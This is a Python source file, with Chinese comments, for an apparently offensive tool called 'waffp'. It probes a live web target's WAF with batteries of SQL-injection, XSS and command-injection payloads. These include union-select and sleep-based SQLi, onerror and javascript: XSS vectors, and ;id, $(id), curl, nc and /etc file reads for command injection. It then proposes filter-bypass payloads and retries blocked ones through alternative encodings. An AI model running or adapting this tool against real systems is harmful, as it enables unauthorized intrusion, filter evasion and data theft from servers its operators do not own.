#!/usr/bin/env python3
"""waffp —— WAF 规则画像器(单 token 探测矩阵 → 封/放清单 + 差集载荷建议)。

定位:黑名单型 WAF/过滤规则的系统性画像。payload 被拦后第一反应不是
猜绕过,而是跑本工具:单 token 逐发探测,聚类 BLOCKED/PASS/DELAY,
输出「封什么/放什么」与**差集算子**建议——实战收敛:SQLi 规则常封
「引号+><=+-*/!」却漏 `; & | ^ ( , ~`,命令注入常封 ping/ls/cat 却放行
echo/head/find/grep/base64。

用法:
  # SQLi 语境(登录/查询参数):
  waffp.py --url http://h/login.php --field username --method POST \
           [--extra password=x] [--base-value admin] [--cookie k=v]
  # 命令注入语境:
  waffp.py --url http://h/diag.php --field cmd --method POST --context cmd
  # GET 参数:
  waffp.py --url "http://h/?id=1" --field id --method GET

输出:一行一探测 `[BLOCK]/[PASS ]/[DELAY] <token>`,末尾:
  - 封禁面(触发的 token 族)
  - 放行面(可用差集)
  - 构造好的差集载荷建议(可直接手试)
DELAY = 200 且耗时超阈(可能已执行,时序信号;注意 403+耗时不算证据)。
退出码 0;基线本身被拦则报错退 1(先解决 IP/路径封锁)。
"""
from __future__ import annotations

import argparse
import concurrent.futures as cf
import os
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from channels import probe_channels  # noqa: E402

try:
    import requests
except ImportError:  # pragma: no cover
    print("waffp.py needs `requests`", file=sys.stderr)
    sys.exit(2)

BLOCK_CODES = {403, 406, 412, 418, 429, 501}
DELAY_S = 2.5

# ---------------- SQLi 语境 token 电池(实战收敛的最小充分集) ----------------
SQLI_TOKENS: list[tuple[str, str]] = [
    # (标签, 载荷)——base-value 会被拼进 {} 处
    ("quote", "{b}'"),
    ("hash-comment", "{b}'#"),
    ("dash-comment", "{b}'--"),
    ("dash-comment-sp", "{b}' -- -"),
    ("gt", "{b}'>x#"),
    ("lt", "{b}'<x#"),
    ("eq", "{b}'=x#"),
    ("plus", "{b}'+x#"),
    ("minus", "{b}'-x#"),
    ("star", "{b}'*x#"),
    ("slash", "{b}'/x#"),
    ("bang", "{b}'!x#"),
    ("semi", "{b}';x#"),
    ("amp", "{b}'&x#"),
    ("pipe", "{b}'|x#"),
    ("caret", "{b}'^x#"),
    ("paren", "{b}'(x)#"),
    ("comma", "{b}',x#"),
    ("tilde", "{b}'~x#"),
    ("or-end", "{b}' or"),
    ("or-1", "{b}' or 1"),
    ("or-quote", "x' or '"),
    ("and", "{b}' and '1"),
    ("union", "' union select 1#"),
    ("xor", "{b}' xor 1#"),
    ("rlike", "{b}' rlike 'a'#"),
    ("like", "{b}' like '"),
    ("regexp", "{b}' REGEXP 'a'#"),
    ("sleep-call", "sleep(3)"),
    ("benchmark", "benchmark(3,3)"),
    ("c-comment", "{b}'/**/or/**/'1'='1"),
    ("ver-comment", "{b}'/*!or*/'1'='1"),
    ("hint-comment", "{b}'/*+or*/1#"),
    ("nullbyte", "'%00 or"),
    ("double-enc", "{b}%2527%2520OR"),
    ("iis-unicode", "%u0027+OR+%u00271%u0027%3D%271"),
    ("space-enc", "{b}%0aor%0a1#"),
]

# ---------------- XSS 语境 token 电池(反射点画像) ----------------
# 目的:反射型 XSS 点被 WAF 拦时,一发摸清 封/放 矩阵,直接给出可用执行向量。
XSS_TOKENS: list[tuple[str, str]] = [
    # 标签族(裸标签)
    ("tag-x", "<x>x</x>"),
    ("tag-a", "<a href=foo>x</a>"),
    ("tag-img", "<img src=x>"),
    ("tag-div", "<div>x</div>"),
    ("tag-form", "<form action=foo></form>"),
    ("tag-video", "<video poster=x></video>"),
    ("tag-body", "<body background=x>"),
    ("tag-input", "<input type=image src=x>"),
    ("tag-script", "<script>x</script>"),
    ("tag-svg", "<svg></svg>"),
    ("tag-iframe", "<iframe></iframe>"),
    ("tag-object", "<object data=x>"),
    ("tag-embed", "<embed src=x>"),
    ("tag-style", "<style>x</style>"),
    ("tag-link", "<link rel=stylesheet href=x>"),
    ("tag-meta", "<meta http-equiv=refresh content=0;url=x>"),
    # 事件族(<x 载体隔离标签黑白名单的影响)
    ("evt-plain", "onerror="),
    ("evt-in-tag", "<x onxxx=1>"),
    ("evt-img", "<img src=x onerror=alert(1)>"),
    ("evt-nl-before-eq", "<img src=x onerror\n=alert(1)>"),
    ("evt-tab-before-eq", "<img src=x onerror\t=alert(1)>"),
    ("evt-space-before-eq", "<img src=x onerror =alert(1)>"),
    ("evt-break-name", "<img src=x o\nnerror=alert(1)>"),
    ("evt-pad", "<img src=x " + "A"*500 + " onerror=alert(1)>"),
    ("evt-unclosed", "<img src=x onerror=alert(1)"),
    # 伪协议族
    ("proto-js-bare", "javascript:"),
    ("proto-js-href", "<a href=javascript:alert(1)>x</a>"),
    ("proto-js-tab", "<a href=\"jav\tascript:alert(1)\">x</a>"),
    ("proto-js-nl", "<a href=\"jav\nascript:alert(1)\">x</a>"),
    ("proto-js-ent", "<a href=\"&#106;avascript:alert(1)\">x</a>"),
    ("proto-js-colon-ent", "<a href=\"javascript&colon;alert(1)\">x</a>"),
    ("proto-vbs", "<a href=vbscript:alert(1)>x</a>"),
    ("proto-data", "data:text/html,x"),
    # JS 关键词族(裸词,查内容过滤)
    ("kw-alert", "alert(1)"),
    ("kw-fetch", "fetch(1)"),
    ("kw-eval", "eval(1)"),
    ("kw-btoa", "btoa(1)"),
    ("kw-location", "location=x"),
    ("kw-doccookie", "document.cookie"),
    ("kw-docbracket", "document['cookie']"),
    ("kw-fromcharcode", "String.fromCharCode(65)"),
    ("kw-docwrite", "document.write(1)"),
    ("kw-import", "import(1)"),
    ("kw-newimage", "new Image()"),
    ("kw-xhr", "XMLHttpRequest"),
    ("kw-winopen", "window.open(1)"),
    ("kw-docidx", "document[1]"),
    ("kw-topidx", "top[1]"),
    ("kw-autofocus", "autofocus"),
]

# ---------------- 命令注入语境 token 电池 ----------------
CMD_TOKENS: list[tuple[str, str]] = [
    ("ctrl-echo", "echo hi"),
    ("semi-chain", "echo hi;id"),
    ("pipe-chain", "echo hi|id"),
    ("andand", "echo hi&&id"),
    ("backtick", "echo `id`"),
    ("dollar", "echo $(id)"),
    ("newline", "echo hi\nid"),
    ("gt-out", "echo hi>out"),
    ("lt-in", "head</etc/hostname"),
    ("cmd-ping", "ping 127.0.0.1"),
    ("cmd-ls", "ls"),
    ("cmd-cat", "cat /etc/hostname"),
    ("cmd-id", "id"),
    ("cmd-pwd", "pwd"),
    ("cmd-whoami", "whoami"),
    ("cmd-wget", "wget x"),
    ("cmd-curl", "curl x"),
    ("cmd-nc", "nc x"),
    ("cmd-sh", "sh -c id"),
    ("cmd-bash", "bash -c id"),
    ("cmd-python", "python3 -c 1"),
    ("cmd-php", "php -r 1"),
    ("cmd-echo", "echo /*"),
    ("cmd-head", "head /etc/hostname"),
    ("cmd-tail", "tail /etc/hostname"),
    ("cmd-grep", "grep x /etc/hostname"),
    ("cmd-find", "find / -maxdepth 1"),
    ("cmd-awk", "awk 1 /etc/hostname"),
    ("cmd-base64", "base64 /etc/hostname"),
    ("cmd-od", "od /etc/hostname"),
    ("cmd-dd", "dd if=/etc/hostname"),
    ("cmd-env", "env"),
    ("cmd-xxd", "xxd /etc/hostname"),
]


_CTX_MAP = {"sqli": SQLI_TOKENS, "cmd": CMD_TOKENS, "xss": XSS_TOKENS}

def build_tokens(context: str, base: str) -> list[tuple[str, str]]:
    toks = _CTX_MAP.get(context, SQLI_TOKENS)
    return [(tag, p.replace("{b}", base)) for tag, p in toks]


def send(sess: requests.Session, args, value: str) -> tuple[str, int, float, int]:
    t0 = time.time()
    try:
        if args.method.upper() == "GET":
            r = sess.get(args.url, params={args.field: value},
                         cookies=_ck(args), timeout=args.timeout,
                         allow_redirects=False)
        else:
            data = dict(kv.split("=", 1) for kv in args.extra.split(",") if kv)
            data[args.field] = value
            r = sess.post(args.url, data=data, cookies=_ck(args),
                          timeout=args.timeout, allow_redirects=False)
        return ("OK", r.status_code, time.time() - t0, len(r.text))
    except Exception as e:
        return (f"ERR:{type(e).__name__}", 0, time.time() - t0, 0)


def _ck(args) -> dict:
    out = {}
    for c in args.cookie or []:
        k, _, v = c.partition("=")
        out[k] = v
    return out


def classify(status: int, dt: float, body_len: int, blocked_body: int) -> str:
    if status in BLOCK_CODES:
        return "BLOCK"
    if status == 200 and dt > DELAY_S:
        return "DELAY"
    return "PASS"


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(prog="waffp", description="WAF 规则画像器")
    ap.add_argument("--url", required=True)
    ap.add_argument("--field", required=True, help="注入参数名")
    ap.add_argument("--method", default="POST", choices=["POST", "GET"])
    ap.add_argument("--context", default="sqli", choices=["sqli", "cmd", "xss"])
    ap.add_argument("--base-value", default="admin",
                    help="干净基值(拼进载荷,默认 admin)")
    ap.add_argument("--extra", default="", help="其余参数 k=v,k=v")
    ap.add_argument("--cookie", action="append", help="Cookie k=v,可重复")
    ap.add_argument("-t", "--threads", type=int, default=4)
    ap.add_argument("--timeout", type=float, default=12)
    ap.add_argument("--baseline-body", type=int, default=0,
                    help="基线响应字节数(0=自动取第一发干净值)")
    ap.add_argument("--skip-channels", action="store_true",
                    help="跳过编码通道矩阵(默认:存在拦截项时自动对最典型被拦载荷跑 7 通道)")
    args = ap.parse_args(argv)

    sess = requests.Session()
    st, code, dt, blen = send(sess, args, args.base_value)
    if st != "OK" or code in BLOCK_CODES:
        print(f"[waffp] 基线({args.base_value!r})即被拦/出错:{st} {code}——"
              f"先确认目标可达、参数正确", file=sys.stderr)
        return 1
    if not args.baseline_body:
        args.baseline_body = blen
    print(f"# 基线: {st} {code} {blen}B {dt:.1f}s;语景={args.context} "
          f"field={args.field}", file=sys.stderr)

    tokens = build_tokens(args.context, args.base_value)
    results: list[tuple[str, str, int, float, int]] = []

    def work(tv):
        tag, val = tv
        st, code, dt, blen = send(sess, args, val)
        return tag, classify(code, dt, blen, args.baseline_body), code, dt, val

    with cf.ThreadPoolExecutor(max_workers=args.threads) as ex:
        results = list(ex.map(work, tokens))

    blocked = [r for r in results if r[1] == "BLOCK"]
    passed = [r for r in results if r[1] == "PASS"]
    delayed = [r for r in results if r[1] == "DELAY"]

    for tag, cls, code, dt, val in results:
        mark = {"BLOCK": "[BLOCK]", "PASS": "[PASS ]", "DELAY": "[DELAY]"}[cls]
        print(f"{mark} {tag:14} {dt:4.1f}s {code} {val!r}")

    print(f"\n# 封禁面({len(blocked)}): " +
          " ".join(t for t, *_ in blocked) if blocked else "# 封禁面: (空)")
    print(f"# 放行面({len(passed)}): " +
          " ".join(t for t, *_ in passed) if passed else "# 放行面: (空)")
    if delayed:
        print("# 时序信号(可能已执行,需复测验证): " +
              " ".join(f"{t}({dt:.1f}s)" for t, _, _, dt, _ in delayed))

    b = args.base_value
    if args.context != "cmd":
        ops = {"semi": ";", "amp": "&", "pipe": "|", "caret": "^",
               "paren": "(", "comma": ",", "tilde": "~"}
        free_ops = {t: ops[t] for t in ops if any(
            r[0] == t and r[1] in ("PASS", "DELAY") for r in results)}
        quote_ok = any(r[0] == "quote" and r[1] != "BLOCK" for r in results)
        hash_ok = any(r[0] == "hash-comment" and r[1] != "BLOCK" for r in results)
        if free_ops and quote_ok:
            sug = [f"{b}'{o}x#" for o in free_ops.values()]
            if not hash_ok:  # # 不可用时用 -- 收尾(-- 若放行)
                if any(r[0] == "dash-comment-sp" and r[1] != "BLOCK" for r in results):
                    sug = [f"{b}'{o}x -- -" for o in free_ops.values()]
                else:
                    sug = [f"{b}'{o}x" for o in free_ops.values()]
            print("# 差集载荷建议(SQLi): " + "  ".join(sug))
        cmt = [t for t, *_ in passed
               if t in ("c-comment", "ver-comment", "hint-comment")]
        if cmt:
            print(f"# 注释形态放行: {cmt}(可作分隔/隐藏关键词)")
    else:
        good_cmds = [t[4:] for t, *_ in passed if t.startswith("cmd-")]
        if good_cmds:
            print(f"# 命令差集建议: 读文件 head/<path> 或 grep;枚举 "
                  f"echo /*;编码外带 base64/<path>;可用词 {good_cmds}")
        chain = [t for t in ("semi-chain", "pipe-chain", "andand",
                             "backtick", "dollar") if any(
            r[0] == t and r[1] != "BLOCK" for r in results)]
        if chain:
            print(f"# 链式算子放行: {chain}")

    # ---- 编码通道矩阵:被拦 payload 换传输形态重发(gzip 教训) ----
    if blocked and not args.skip_channels:
        pref = [t for t in ("union", "dash-comment", "hash-comment", "or-1",
                            "cmd-cat", "cmd-ls", "tag-script", "evt-img",
                            "proto-js-href") if t in {b[0] for b in blocked}]
        tag = pref[0] if pref else blocked[0][0]
        payload = next(v for t, v in tokens if t == tag)
        fields = dict(kv.split("=", 1) for kv in args.extra.split(",") if kv)
        fields[args.field] = payload
        print(f"\n# 通道矩阵(载荷={payload!r} 基线 urlencode 已拦):")
        for ch, st, note in probe_channels(sess, args.url, fields,
                                           lambda s: s in BLOCK_CODES,
                                           args.timeout):
            star = " ★" if "穿透" in note else ""
            print(f"  [{ch:10}] {st} {note}{star}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
